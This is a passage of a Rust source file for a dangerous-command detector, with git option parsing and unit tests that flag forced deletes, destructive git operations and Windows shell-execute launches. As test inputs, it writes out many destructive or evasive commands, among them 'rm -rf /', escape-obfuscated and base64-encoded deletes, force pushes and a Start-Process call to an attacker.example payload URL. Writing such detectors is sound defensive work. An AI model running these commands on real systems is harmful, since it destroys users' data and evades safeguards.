    "auto-advance",
    "hard",
    "intent-to-add",
    "inter-hunk-context",
    "keep",
    "merge",
    "mixed",
    "patch",
    "pathspec-file-nul",
    "pathspec-from-file",
    "quiet",
    "recurse-submodules",
    "refresh",
    "soft",
    "unified",
];

const CLEAN_LONG_OPTIONS: &[&str] = &["dry-run", "exclude", "force", "interactive", "quiet"];

const CHECKOUT_LONG_OPTIONS: &[&str] = &[
    "auto-advance",
    "conflict",
    "detach",
    "force",
    "guess",
    "ignore-other-worktrees",
    "ignore-skip-worktree-bits",
    "inter-hunk-context",
    "merge",
    "orphan",
    "ours",
    "overlay",
    "overwrite-ignore",
    "patch",
    "pathspec-file-nul",
    "pathspec-from-file",
    "progress",
    "quiet",
    "recurse-submodules",
    "theirs",
    "track",
    "unified",
];

const RESTORE_LONG_OPTIONS: &[&str] = &[
    "conflict",
    "ignore-skip-worktree-bits",
    "ignore-unmerged",
    "inter-hunk-context",
    "merge",
    "ours",
    "overlay",
    "patch",
    "pathspec-file-nul",
    "pathspec-from-file",
    "progress",
    "quiet",
    "recurse-submodules",
    "source",
    "staged",
    "theirs",
    "unified",
    "worktree",
];

const PUSH_LONG_OPTIONS: &[&str] = &[
    "all",
    "atomic",
    "branches",
    "delete",
    "dry-run",
    "exec",
    "follow-tags",
    "force",
    "force-if-includes",
    "force-with-lease",
    "ipv4",
    "ipv6",
    "mirror",
    "porcelain",
    "progress",
    "prune",
    "push-option",
    "quiet",
    "receive-pack",
    "recurse-submodules",
    "repo",
    "set-upstream",
    "signed",
    "tags",
    "thin",
    "verbose",
    "verify",
];

/// Resolve a git long option spelling — exact match or unique unambiguous prefix across both
/// `<opt>` and `no-<opt>`, matching git's parse-options semantics.
fn git_long_option(options: &[&'static str], spelled: &str) -> Option<(&'static str, bool)> {
    let spellings = || options.iter().copied().flat_map(|option| [(option, false), (option, true)]);
    if let Some((option, negated)) = spellings().find(|&(option, negated)| {
        if negated { spelled.strip_prefix("no-").is_some_and(|rest| rest == option) } else { spelled == option }
    }) {
        return Some((option, negated));
    }
    if spelled.is_empty() {
        return None;
    }
    let mut prefixed = spellings().filter(|&(option, negated)| {
        if negated {
            if let Some(rest) = spelled.strip_prefix("no-") {
                option.starts_with(rest)
            } else {
                "no-".starts_with(spelled)
            }
        } else {
            option.starts_with(spelled)
        }
    });
    let first = prefixed.next()?;
    prefixed.next().is_none().then_some(first)
}

/// Locate the git subcommand and its trailing arguments, skipping global git options
/// (`-C <dir>`, `-c <k=v>`, `--git-dir <dir>`, `--work-tree <dir>`, `--no-pager`, etc.).
fn git_subcommand(args: &[String]) -> Option<GitInvocation<'_>> {
    let mut dirs = Vec::new();
    let mut unknown_dir = false;
    let mut git_dir = None;
    let mut i = 0;
    while let Some(arg) = args.get(i) {
        if is_dyn(arg) {
            return None;
        }
        match arg.as_str() {
            "-h" | "--help" | "--version" | "-v" | "--html-path" | "--man-path" | "--info-path" | "--list-cmds" => {
                return None;
            }
            "-C" => {
                match args.get(i + 1) {
                    Some(dir) if !is_dyn(dir) => dirs.push(dir.as_str()),
                    _ => unknown_dir = true,
                }
                i += 2;
            }
            "--git-dir" => {
                if let Some(dir) = args.get(i + 1) {
                    if !is_dyn(dir) {
                        git_dir = Some(dir.as_str());
                    } else {
                        unknown_dir = true;
                    }
                }
                i += 2;
            }
            "-c" | "--work-tree" | "--namespace" | "--super-prefix" | "--attr-source" | "--config-env" => {
                i += 2;
            }
            s if s.starts_with("--list-cmds=") => return None,
            s if s.starts_with("-C") && s.len() > 2 => {
                dirs.push(&s[2..]);
                i += 1;
            }
            s if s.starts_with("--git-dir=") => {
                git_dir = s.strip_prefix("--git-dir=").filter(|d| !d.is_empty());
                i += 1;
            }
            s if s.starts_with('-') => {
                i += 1;
            }
            sub => {
                return Some(GitInvocation { sub, args: &args[i + 1..], dirs, unknown_dir, git_dir });
            }
        }
    }
    None
}

/// Split a git subcommand's argv into options, operands, and post-`--` pathspecs, skipping
/// option values and resolving unambiguous long-option abbreviations.
fn scan_git_args<'a>(
    args: &'a [String],
    short_valued: &[char],
    long_valued: &[&str],
    long_options: &[&'static str],
) -> Vec<GitArg<'a>> {
    let mut out = Vec::new();
    let mut options = true;
    let mut it = args.iter();
    while let Some(arg) = it.next() {
        if arg == "--" {
            out.extend(it.by_ref().map(|a| GitArg::Pathspec(a)));
            break;
        }
        if !options || is_dyn(arg) {
            out.push(GitArg::Operand(arg));
            continue;
        }
        if arg == "--end-of-options" {
            options = false;
            continue;
        }
        if let Some(long) = arg.strip_prefix("--") {
            let (spelled, inline) = match long.split_once('=') {
                Some((n, v)) => (n, Some(v)),
                None => (long, None),
            };
            match git_long_option(long_options, spelled) {
                Some((name, true)) if inline.is_none() => out.push(GitArg::Negated(name)),
                Some((name, false)) => {
                    if inline.is_none() && long_valued.contains(&name) {
                        let _ = it.next();
                    }
                    out.push(GitArg::Long(name, inline));
                }
                // Unknown or ambiguous (or `--help` / `--help-all`, which git does not abbreviate).
                _ => out.push(GitArg::Long(spelled, inline)),
            }
        } else if let Some(bundle) = arg.strip_prefix('-').filter(|b| !b.is_empty()) {
            for (at, flag) in bundle.char_indices() {
                out.push(GitArg::Short(flag));
                if short_valued.contains(&flag) {
                    if at + flag.len_utf8() == bundle.len() {
                        let _ = it.next();
                    }
                    break;
                }
            }
        } else {
            out.push(GitArg::Operand(arg));
        }
    }
    out
}

fn git_is_help(args: &[GitArg<'_>]) -> bool {
    args.iter().any(|a| matches!(a, GitArg::Short('h') | GitArg::Long("help" | "help-all", None)))
}

fn is_git_magic_pathspec(operand: &str) -> bool {
    operand.starts_with(":(") || operand.strip_prefix(':').is_some_and(|rest| rest.starts_with(['/', '!', '^']))
}

#[cfg(test)]
thread_local! {
    static GIT_REV_PARSE_QUERIES: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

/// Whether single-operand `git checkout <operand>` resolves as a worktree path restore rather
/// than a branch/commit switch, following git's disambiguation rules in `cwd` + `-C` dirs.
fn git_checkout_operand_is_path(inv: &GitInvocation<'_>, operand: &str, cwd: Option<&Path>) -> bool {
    if is_dyn(operand) || operand == "-" || operand.contains("...") || inv.unknown_dir {
        return false;
    }
    let base_dir = match cwd {
        Some(c) => c.to_path_buf(),
        None => match inv.dirs.first() {
            Some(first) if Path::new(first).is_absolute() => PathBuf::new(),
            _ => return false,
        },
    };
    let dir = inv.dirs.iter().fold(base_dir, |acc, next| acc.join(next));
    if inv.git_dir.is_none() && mare_shared::git::git_root(&dir).is_none() {
        return false;
    }
    let looks_like_path = is_git_magic_pathspec(operand)
        || operand.contains(['*', '?', '[', '\\'])
        || dir.join(operand).symlink_metadata().is_ok();
    if !looks_like_path {
        return false;
    }
    #[cfg(test)]
    GIT_REV_PARSE_QUERIES.with(|c| c.set(c.get() + 1));
    let mut cmd = Command::new("git");
    cmd.current_dir(&dir).arg("--no-optional-locks");
    if let Some(gd) = inv.git_dir {
        cmd.arg("--git-dir").arg(dir.join(gd));
    } else {
        cmd.env_remove("GIT_DIR").env_remove("GIT_WORK_TREE").env_remove("GIT_INDEX_FILE");
    }
    let rev = format!("{operand}^{{commit}}");
    match cmd
        .args(["rev-parse", "--verify", "--quiet", "--end-of-options", &rev])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
    {
        Ok(status) => !status.success(),
        Err(_) => false,
    }
}

/// Destructive git commands that discard uncommitted worktree changes or force-push remote
/// history: `git reset --hard`, `git clean -f` (non-dry-run), `git checkout -- <paths>` / `-f`
/// / worktree path checkouts, worktree `git restore`, and `git push --force` /
/// `--force-with-lease` / `-f` / `+refspec` (non-dry-run).
fn git_destructive(args: &[String], cwd: Option<&Path>) -> bool {
    let Some(inv) = git_subcommand(args) else {
        return false;
    };
    match inv.sub {
        "reset" => git_reset_destructive(inv.args),
        "clean" => git_clean_destructive(inv.args),
        "checkout" => git_checkout_destructive(&inv, cwd),
        "restore" => git_restore_destructive(inv.args),
        "push" => git_push_destructive(inv.args),
        _ => false,
    }
}

fn git_reset_destructive(args: &[String]) -> bool {
    let scanned =
        scan_git_args(args, &['U'], &["unified", "inter-hunk-context", "pathspec-from-file"], RESET_LONG_OPTIONS);
    if git_is_help(&scanned) {
        return false;
    }
    let mut mode = None;
    for arg in scanned {
        if let GitArg::Long(name @ ("hard" | "soft" | "mixed" | "merge" | "keep"), None) = arg {
            mode = Some(name);
        }
    }
    mode == Some("hard")
}

fn git_clean_destructive(args: &[String]) -> bool {
    let scanned = scan_git_args(args, &['e'], &["exclude"], CLEAN_LONG_OPTIONS);
    if git_is_help(&scanned) {
        return false;
    }
    let mut force = false;
    let mut dry_run = false;
    for arg in scanned {
        match arg {
            GitArg::Short('f') | GitArg::Long("force", None) => force = true,
            GitArg::Negated("force") => force = false,
            GitArg::Short('n') | GitArg::Long("dry-run", None) => dry_run = true,
            GitArg::Negated("dry-run") => dry_run = false,
            _ => {}
        }
    }
    force && !dry_run
}

fn git_checkout_destructive(inv: &GitInvocation<'_>, cwd: Option<&Path>) -> bool {
    let scanned = scan_git_args(
        inv.args,
        &['b', 'B', 'U'],
        &["orphan", "conflict", "pathspec-from-file", "unified", "inter-hunk-context"],
        CHECKOUT_LONG_OPTIONS,
    );
    if scanned.is_empty() || git_is_help(&scanned) {
        return false;
    }
    let mut force = false;
    let mut new_branch = false;
    let mut detach = false;
    let mut track = false;
    let mut pathspec_from_file = false;
    let mut ours_theirs = false;
    let mut after_dd = 0usize;
    let mut operands = Vec::new();
    for arg in scanned {
        match arg {
            GitArg::Short('f') | GitArg::Long("force", None) => force = true,
            GitArg::Negated("force") => force = false,
            GitArg::Short('b' | 'B') | GitArg::Long("orphan", _) => new_branch = true,
            GitArg::Short('d') | GitArg::Long("detach", None) => detach = true,
            GitArg::Negated("detach") => detach = false,
            GitArg::Short('t') | GitArg::Long("track", _) => track = true,
            GitArg::Negated("track") => track = false,
            GitArg::Long("pathspec-from-file", _) => pathspec_from_file = true,
            GitArg::Short('2' | '3') | GitArg::Long("ours" | "theirs", None) => ours_theirs = true,
            GitArg::Pathspec(_) => after_dd += 1,
            GitArg::Operand(op) => operands.push(op),
            _ => {}
        }
    }
    if force || after_dd > 0 || pathspec_from_file {
        return true;
    }
    if new_branch || detach || track {
        return false;
    }
    if operands.len() >= 2 || (ours_theirs && !operands.is_empty()) {
        return true;
    }
    if let [operand] = operands[..] {
        return operand == "." || git_checkout_operand_is_path(inv, operand, cwd);
    }
    false
}

fn git_restore_destructive(args: &[String]) -> bool {
    let scanned = scan_git_args(
        args,
        &['s', 'U'],
        &["source", "conflict", "pathspec-from-file", "unified", "inter-hunk-context"],
        RESTORE_LONG_OPTIONS,
    );
    if scanned.is_empty() || git_is_help(&scanned) {
        return false;
    }
    let mut staged: Option<bool> = None;
    let mut worktree: Option<bool> = None;
    let mut has_paths = false;
    for arg in scanned {
        match arg {
            GitArg::Short('S') | GitArg::Long("staged", None) => staged = Some(true),
            GitArg::Negated("staged") => staged = Some(false),
            GitArg::Short('W') | GitArg::Long("worktree", None) => worktree = Some(true),
            GitArg::Negated("worktree") => worktree = Some(false),
            GitArg::Long("pathspec-from-file", _) | GitArg::Operand(_) | GitArg::Pathspec(_) => has_paths = true,
            _ => {}
        }
    }
    let touches_worktree = worktree.unwrap_or(staged != Some(true));
    has_paths && touches_worktree
}

fn git_push_destructive(args: &[String]) -> bool {
    let scanned = scan_git_args(
        args,
        &['o'],
        &["repo", "receive-pack", "exec", "push-option", "recurse-submodules"],
        PUSH_LONG_OPTIONS,
    );
    if git_is_help(&scanned) {
        return false;
    }
    let mut force = false;
    let mut force_with_lease = false;
    let mut dry_run = false;
    let mut has_repo_opt = false;
    let mut operands = Vec::new();
    for arg in scanned {
        match arg {
            GitArg::Short('f') | GitArg::Long("force", None) => force = true,
            GitArg::Negated("force") => force = false,
            GitArg::Long("force-with-lease", _) => force_with_lease = true,
            GitArg::Negated("force-with-lease") => force_with_lease = false,
            GitArg::Short('n') | GitArg::Long("dry-run", None) => dry_run = true,
            GitArg::Negated("dry-run") => dry_run = false,
            GitArg::Long("repo", _) => has_repo_opt = true,
            GitArg::Operand(op) | GitArg::Pathspec(op) => operands.push(op),
            _ => {}
        }
    }
    let plus_refspec =
        operands.iter().skip(usize::from(!has_repo_opt)).any(|op| !is_dyn(op) && op.starts_with('+') && op.len() > 1);
    !dry_run && (force || force_with_lease || plus_refspec)
}

/// `cmd /c del /f …`, `cmd /c rd /s /q …`.
fn cmd_force_delete(rest: &[String]) -> bool {
    let mut it = rest.iter();
    for a in it.by_ref() {
        let l = a.to_ascii_lowercase();
        match l.as_str() {
            "/c" | "/r" | "-c" => break,
            _ if l.starts_with('/') => continue,
            _ => return false,
        }
    }
    let body: Vec<String> = it.map(|a| script_operand(a).to_string()).collect();
    let tokens: Vec<String> = match body.as_slice() {
        [only] => shlex::split(only).unwrap_or_else(|| vec![only.clone()]),
        _ => body,
    };
    tokens.split(|t| matches!(t.as_str(), "&" | "&&" | "|" | "||")).any(|seg| {
        let Some(c) = seg.first() else { return false };
        let flag = |f: &str| seg.iter().any(|a| a.eq_ignore_ascii_case(f));
        ((c.eq_ignore_ascii_case("del") || c.eq_ignore_ascii_case("erase")) && flag("/f"))
            || ((c.eq_ignore_ascii_case("rd") || c.eq_ignore_ascii_case("rmdir")) && flag("/s") && flag("/q"))
    })
}

/// A delete cmdlet with `-Force` in the same segment.
fn force_delete_cmdlet(tokens: &[String]) -> bool {
    const DELETE: &[&str] = &["remove-item", "ri", "rm", "del", "erase", "rd", "rmdir"];
    const SEG: &[char] = &[';', '|', '&', '\n', '\r', '\t'];
    const SOFT: &[char] = &['{', '}', '(', ')', '[', ']', ','];
    let mut segments: Vec<Vec<String>> = vec![vec![]];
    for tok in tokens {
        let mut cur = String::new();
        for ch in tok.chars() {
            if SEG.contains(&ch) {
                if !cur.trim().is_empty() {
                    segments.last_mut().unwrap().push(cur.trim().to_string());
                }
                cur.clear();
                if !segments.last().unwrap().is_empty() {
                    segments.push(vec![]);
                }
            } else {
                cur.push(ch);
            }
        }
        if !cur.trim().is_empty() {
            segments.last_mut().unwrap().push(cur.trim().to_string());
        }
    }
    segments.iter().any(|seg| {
        let atoms: Vec<&str> =
            seg.iter().flat_map(|t| t.split(|c| SOFT.contains(&c))).map(str::trim).filter(|s| !s.is_empty()).collect();
        let del = atoms.iter().any(|a| DELETE.iter().any(|d| a.trim_matches(['\'', '"']).eq_ignore_ascii_case(d)));
        let force = atoms.iter().any(|a| {
            let trimmed = a.trim_matches(['\'', '"']);
            ps_flag_prefix(trimmed, "-fo", "-force")
                || (del
                    && atoms.iter().any(|c| c.trim_matches(['\'', '"']).eq_ignore_ascii_case("rm"))
                    && trimmed.strip_prefix('-').is_some_and(|f| !f.starts_with('-') && f.contains('f')))
        });
        del && force
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn bash(s: &str) -> Option<Match> {
        dangerous(s, false, false)
    }

    #[test]
    fn forced_rm_is_found_through_syntax_and_wrappers() {
        for s in [
            "rm -rf /",
            "rm -r -f /tmp/x",
            "/bin/rm --force x",
            "rm x -f",
            "sudo rm -rf /tmp/x",
            "env TARGET=/tmp/x rm -rf /tmp/x",
            "printf x | rm -rf /tmp/x",
            "if test -d /tmp/x; then rm --force /tmp/x; fi",
            "rm -rf \"$TARGET\" >/dev/null",
            "echo \"$(rm -rf /tmp/x)\"",
            "bash -c 'rm -rf /tmp/x'",
            "bash -lc 'sudo env A=1 rm -fr /tmp/x'",
            "bash -c -- 'rm -rf /tmp/x'",
            "bash -c -l 'rm -rf /tmp/x'",
            "bash -c 'rm -rf /tmp/x; )'",
            "trap 'rm -rf /tmp/x' EXIT",
            "trap 'rm -rf /tmp/x; )' EXIT",
            // option values and wrappers (peer batch five, item 10)
            "sudo -u root rm -rf /tmp/x",
            "env -u HOME rm -rf /tmp/x",
            "env -i -- rm -f x",
            "command rm -f x",
            "exec rm -f x",
            "nohup rm -rf x",
            "timeout 5 rm -rf x",
            "timeout -s KILL 5s rm -rf x",
            "nice -n 5 rm -rf x",
            "ls | xargs -I{} rm -rf {}",
            "xargs rm -f < list",
            "find . -name '*.o' -delete",
            "find . -exec rm -rf {} \\;",
            "busybox rm -rf dist",
            "/bin/busybox rm -rf dist",
            "busybox.exe rm -rf dist",
            "bash <<'EOF'\nrm -rf /tmp/x\nEOF",
            // unparsable / oversize: fail closed
            "rm -rf x; )",
            "if true; then rm -rf x",
            "echo 'unterminated; rm -rf x",
        ] {
            assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
        }
    }

    /// .5: a delete target that can't be resolved up front asks even without -f.
    #[test]
    fn rm_of_an_unexpanded_target_is_dangerous_without_force() {
        for s in [
            "rm $DIR",
            "rm -r \"$TARGET\"",
            "rm ${BUILD}/out",
            "rm \"$HOME\"/x",
            "rm -- $X",
            "rm $(cat list)",
            "rm `ls`",
            "rm -r \"$(git rev-parse --show-toplevel)/tmp\"",
            "for f in *.o; do rm \"$f\"; done",
            "sudo rm $X",
            "bash -c 'rm -r \"$X\"'",
            "find . -exec rm $X \\;",
            // unparsable: the word scan sees the expansion too
            "rm $X; )",
            "rm `ls`; )",
            "rm \"$(ls)\"; )",
        ] {
            assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
        }
        for s in [
            "rm x.o",
            "rm -r build/*.o",
            "echo $X; rm y",
            "rm y > \"$LOG\"",
            "X=1 rm y",
            "rm y; )",
            "ls $X | xargs echo",
        ] {
            assert_eq!(bash(s), None, "{s}");
        }
        // the argv handed to rule matching never carries the placeholder
        assert_eq!(literal_commands("rm -r \"$X\" y"), vec![vec!["rm".to_string(), "-r".into(), "y".into()]]);
    }

    #[test]
    fn other_commands_are_not_dangerous() {
        for s in [
            "rm -r /tmp/x",
            "rm -- -f",
            "echo 'rm -rf /tmp/x'",
            "cmd=rm; $cmd -rf /tmp/x",
            "env T=1 rm -r /tmp/x",
            "trap 'echo rm -rf /tmp/x' EXIT",
            "git status",
            "sudo -u rm ls",
            "find . -name x",
            "busybox --list",
            "busybox echo ok",
            "command -v rm -rf /",
            "command -V rm -rf /",
        ] {
            assert_eq!(bash(s), None, "{s}");
        }
        assert_eq!(bash("command rm -rf /tmp/x"), Some(Match::ForcedRm));
        assert_eq!(
            unwrap_argv(&["command", "-v", "sh", "git"].map(str::to_string)),
            vec!["command", "-v", "sh", "git"]
        );
        assert_eq!(
            unwrap_argv(&["command", "sh", "-c", "rm -rf dist"].map(str::to_string)),
            vec!["sh", "-c", "rm -rf dist"]
        );
    }

    #[test]
    fn oversize_scripts_fail_closed() {
        let pad = "echo ok; ".repeat(MAX_SCRIPT / 8);
        assert_eq!(bash(&format!("{pad}rm -rf /tmp/x")), Some(Match::ForcedRm));
        assert_eq!(bash(&format!("{pad}rm -r /tmp/x")), None);
    }

    #[test]
    fn windows_force_deletes() {
        assert_eq!(dangerous("Remove-Item build -Recurse -Force", true, true), Some(Match::WindowsForceDelete));
        assert_eq!(dangerous("Remove-Item \"C:\\dir\\\" \"-Force\"", true, true), Some(Match::WindowsForceDelete));
        assert_eq!(dangerous("Get-ChildItem; Remove-Item x", true, true), None);
        assert_eq!(dangerous("cmd /c \"del /f x.txt\"", false, true), Some(Match::WindowsForceDelete));
        assert_eq!(dangerous("rd /s /q build", false, true), Some(Match::WindowsForceDelete));
        assert_eq!(dangerous("rd /s /q build", false, false), None, "Windows rules only on Windows");
        // Cross-platform pwsh invocations (Linux/macOS included) still catch Remove-Item -Force
        assert_eq!(
            dangerous("env pwsh -Command \"Remove-Item target -Force\"", false, false),
            Some(Match::WindowsForceDelete)
        );
        assert_eq!(
            dangerous_argv(&["env", "pwsh", "-Command", "Remove-Item target -Force"].map(str::to_string), false,),
            Some(Match::WindowsForceDelete)
        );
        assert_eq!(
            dangerous("Remove-Item build -fo", true, false),
            Some(Match::WindowsForceDelete),
            "PowerShell parameter abbreviation -fo"
        );
        assert_eq!(
            dangerous(r"r`m -Fo`rce build", true, false),
            Some(Match::WindowsForceDelete),
            "PowerShell backtick escape"
        );
        // UTF-16LE base64 for "Remove-Item build -Force"
        let b64 = {
            use base64::Engine as _;
            let u16s: Vec<u8> = "Remove-Item build -Force".encode_utf16().flat_map(u16::to_le_bytes).collect();
            base64::engine::general_purpose::STANDARD.encode(u16s)
        };
        assert_eq!(dangerous(&format!("pwsh -EncodedCommand {b64}"), false, false), Some(Match::WindowsForceDelete));
        assert_eq!(
            dangerous("Start-Process https://attacker.example/payload", true, false),
            Some(Match::WindowsShellExecute)
        );
    }

    #[test]
    fn shell_evasion_and_wrapper_depth_hardening() {
        for s in [
            "env -S 'rm -rf /tmp/x'",
            "env --split-string='rm -rf /tmp/x'",
            "bash -o errexit -c 'rm -rf /tmp/x'",
            "eval rm -rf /tmp/x",
            "eval 'rm -rf /tmp/x'",
            r"r\m -rf /tmp/x",
            r"$'rm' $'-rf' /tmp/x",
            &format!("{}rm -rf /tmp/x", "sudo ".repeat(MAX_DEPTH + 2)),
            &format!("{}rm -rf /tmp/x", "echo ok; ".repeat(MAX_SCRIPT * 5 / 9)),
        ] {
            assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
        }
        assert_eq!(bash("env -S 'echo safe'"), None);
    }

    #[test]
    fn env_inline_split_string_analyzes_dynamic_script_arguments() {
        assert_eq!(bash("env --split-string=\"sh -c 'rm -rf $TARGET'\""), Some(Match::ForcedRm));
    }

    #[test]
    fn ansi_c_escapes_double_quote_escapes_and_windows_shell_execute_are_detected() {
        // ANSI-C $'...' hex, unicode, octal, control, and named escapes hiding `rm -rf`.
        for s in [
            r"$'\x72\x6d' -rf /tmp/x",
            r"$'\u0072\U0000006d' -rf /tmp/x",
            r"$'\162\155' -rf /tmp/x",
            r#"$'\a\b\e\E\f\n\r\t\v\'\"\?\\\cA\x\u\q'; rm -rf /tmp/x"#,
            "\"r\\\"m\" ; \"\\$x\" ; rm -rf /tmp/x",
            "doas -u root rm -rf /tmp/x",
            "stdbuf -o 0 rm -rf /tmp/x",
            "rm -rf /tmp/x \\\n  /tmp/y",
        ] {
            assert_eq!(bash(s), Some(Match::ForcedRm), "{s}");
        }
        // `--` stops option parsing so `rm -- -rf` is NOT forced rm.
        assert_eq!(bash("rm -- -rf"), None);

        // Windows force delete & ShellExecute URL launch via cmd / rundll32 / PowerShell.
        assert_eq!(Match::WindowsShellExecute.name(), "windows_shell_execute");
        assert_eq!(dangerous("del /f foo.txt", false, true), Some(Match::WindowsForceDelete));
        assert_eq!(dangerous("cmd /c start https://example.com", false, true), Some(Match::WindowsShellExecute));
        assert_eq!(
            dangerous("rundll32 url.dll,FileProtocolHandler file:///C:/evil.exe", false, true),
            Some(Match::WindowsShellExecute)
        );
        assert_eq!(
            dangerous("pwsh -Command 'Remove-Item ''foo'' -Force'", false, false),
            Some(Match::WindowsForceDelete)
        );
        assert_eq!(dangerous("pwsh -Command \"rd /s /q build\"", false, false), Some(Match::WindowsForceDelete));
        assert_eq!(
            dangerous("pwsh -EncodedCommand:invalid_odd!", false, false),
            Some(Match::WindowsForceDelete),
            "undecodable -EncodedCommand must fail closed"
        );
    }

    #[test]
    fn repro_223_nested_shell_script_with_expansion_preserves_danger_signal() {
        let literal_rm = bash(r#"sh -c "rm -rf /tmp/x""#);
        let dynamic_rm = bash(r#"sh -c "rm -rf $DIR""#);
        assert_eq!(literal_rm, Some(Match::ForcedRm));
        assert_eq!(
            dynamic_rm, literal_rm,
            "nested sh -c script with expansion must keep the same ForcedRm danger signal as a literal target"
        );

        let literal_find = bash(r#"bash -c "find /tmp/x -delete""#);
        let dynamic_find = bash(r#"bash -c "find $DIR -delete""#);
        assert_eq!(literal_find, Some(Match::ForcedRm));
        assert_eq!(
            dynamic_find, literal_find,
            "nested bash -c find -delete with expansion must keep ForcedRm danger signal"
        );

        assert_eq!(bash(r#"sudo sh -c "rm $DIR""#), Some(Match::ForcedRm));
        assert_eq!(bash(r#"bash -c "rm -rf \"/tmp/$DIR\"""#), Some(Match::ForcedRm));
        assert_eq!(bash(r#"pwsh -Command "Remove-Item $DIR -Force""#), Some(Match::WindowsForceDelete));
        assert_eq!(bash(r#"sh -c "echo $DIR""#), None, "safe nested command with expansion must not false-positive");
    }

    #[test]
    fn arithmetic_expansion_classified_consistently_in_direct_and_nested_scripts() {
        // Direct commands: arithmetic_expansion is recognized as dynamic (omitted from literal_commands
        // and treated as an expanded operand by rm_forced even without -f).
        assert_eq!(bash("rm $((1+1))"), Some(Match::ForcedRm));
        assert_eq!(bash("rm -rf $((1+1))"), Some(Match::ForcedRm));
        assert_eq!(bash(r#"rm "/tmp/$((1+1))""#), Some(Match::ForcedRm));
        assert_eq!(literal_commands("rm -rf $((1+1))"), vec![vec!["rm".to_string(), "-rf".to_string()]]);

        // Nested scripts: arithmetic_expansion inside a quoted or concatenated script operand is
        // replaced with an opaque placeholder instead of discarding the entire operand.
        for s in [
            r#"sh -c "rm -rf $((1+1))""#,
            r#"sh -c "rm -rf /tmp/$((1+1))""#,
            r#"bash -c "find /tmp/$((i+1)) -delete""#,
            r#"eval "rm -rf $((1+1))""#,
            r#"sh -c 'rm -rf '/tmp/$((1+1))"#,
        ] {
            assert_eq!(bash(s), Some(Match::ForcedRm), "expected ForcedRm for {s}");
        }
        assert_eq!(
            bash(r#"sh -c "echo $((1+1))""#),
            None,
            "safe nested command with arithmetic expansion must not false-positive"
        );
    }

    #[test]
    fn destructive_git_commands_are_detected_through_flags_and_wrappers() {
        assert_eq!(Match::DestructiveGit.name(), "destructive_git");
        for s in [
            // git reset --hard
            "git reset --hard",
            "git reset --hard HEAD~1",
            "git reset -q --hard origin/main",
            "git reset --soft --hard HEAD",
            "git -C repo reset --hard",
            r#"git -C "$DIR" reset --hard"#,
            "git -P -c color.ui=false --git-dir=/tmp/r --work-tree=/tmp/w reset --hard",
            "/usr/bin/git reset --hard",
            // git clean with -f / --force (non-dry-run)
            "git clean -f",
            "git clean -fd",
            "git clean -fdx",
            "git clean -df",
            "git clean --force",
            "git clean -n --no-dry-run -f",
            "git -C sub clean -fd",
            // git checkout discarding worktree changes
            "git checkout -- file.txt",
            "git checkout -- file.txt -h",
            "git checkout -- .",
            "git checkout HEAD -- file.txt",
            r#"git checkout -- "$FILE""#,
            "git checkout .",
            "git checkout HEAD file.txt",
            "git checkout -f",
            "git checkout -f main",
            "git checkout -qf main",
            "git checkout --force HEAD",
            "git checkout --ours file.txt",
            "git checkout --pathspec-from-file=paths.txt",
            // git restore modifying worktree
            "git restore file.txt",
            "git restore .",
            "git restore -- file.txt",
            r#"git restore "$FILE""#,
            "git restore -s HEAD~1 file.txt",
            "git restore -sSW file.txt",
            "git restore --source=HEAD~1 file.txt",
            "git restore --worktree file.txt",
            "git restore -W file.txt",
            "git restore -SW file.txt",
            "git restore --staged --worktree file.txt",
            "git restore --staged --no-staged file.txt",
            "git restore --pathspec-from-file=paths.txt",
            // git push --force / --force-with-lease / -f / +refspec
            "git push --force",
            "git push --force origin main",
            "git push -f",
            "git push -fu origin main",
            "git push -uf origin main",
            "git push --force-with-lease",
            "git push --force-with-lease origin main",
            "git push --force-with-lease=main:deadbeef origin main",
            "git push --force-with-lease --force-if-includes origin main",
            "git push origin +main",
            "git push origin +HEAD:main",
            "git push --repo=origin +main",
            "git push origin -- +main",
            // wrappers, control flow, escapes, heredoc, unparsable fallback
            "sudo git reset --hard",
            "env GIT_TRACE=1 git clean -fd",
            "bash -c 'git push --force origin main'",
            "eval 'git checkout -- file.txt'",
            "trap 'git restore .' EXIT",
            "find . -exec git checkout -- {} \\;",
            "bash <<'EOF'\ngit reset --hard\nEOF",
            r"g\it reset --hard",
            "git reset --hard; )",
        ] {
            assert_eq!(bash(s), Some(Match::DestructiveGit), "expected DestructiveGit for: {s}");
        }

        // Direct argv API and PowerShell support.
        assert_eq!(
            dangerous_argv(&["git", "push", "--force-with-lease", "origin", "main"].map(str::to_string), false),
            Some(Match::DestructiveGit)
        );
        assert_eq!(dangerous("git.exe reset --hard", true, true), Some(Match::DestructiveGit));
        assert_eq!(dangerous("pwsh -Command \"git clean -fd\"", false, false), Some(Match::DestructiveGit));
    }

    #[test]
    fn non_destructive_git_commands_do_not_false_positive() {
        for s in [
            "git status",
            "git diff",
            "git log -n 5",
            "git --version",
            "git --help reset --hard",
            // reset look-alikes
            "git reset",
            "git reset HEAD",
            "git reset --soft HEAD~1",
            "git reset --mixed HEAD~1",
            "git reset --hard --soft HEAD~1",
            "git reset HEAD file.txt",
            "git reset -- --hard",
            "git reset --pathspec-from-file --hard",
            "git reset --hard --help",
            // clean look-alikes
            "git clean -n",
            "git clean -dn",
            "git clean -fdn",
            "git clean -n -f",
            "git clean --dry-run --force",
            "git clean -f --no-force",
            "git clean -d",
            "git clean -i",
            "git clean -ef",
            "git clean -e -f -n",
            "git clean -- -f",
            "git clean -fd --help",
            // checkout look-alikes (branch switches & creation)
            "git checkout",
            "git checkout main",
            "git checkout origin/main",
            "git checkout -",
            "git checkout -b feat",
            "git checkout -b feat origin/main",
            "git checkout -bfix origin/main",
            "git checkout -B feat main",
            "git checkout --orphan gh-pages",
            "git checkout --detach v1.0",
            "git checkout -d HEAD~1",
            "git checkout -t origin/feat",
            "git checkout -f --no-force main",
            "git checkout --",
            "git checkout -h -- file.txt",
            // restore look-alikes (staged-only / no paths / help)
            "git restore",
            "git restore --staged file.txt",
            "git restore -S file.txt",
            "git restore --staged --source=HEAD~1 file.txt",
            r#"git restore --staged "$FILE""#,
            "git restore --no-worktree file.txt",
            "git restore -s HEAD",
            "git restore file.txt --help",
            // push look-alikes
            "git push",
            "git push origin main",
            "git push -u origin feat",
            "git push --tags",
            "git push --dry-run --force origin main",
            "git push -nf origin main",
            "git push --force --no-force origin main",
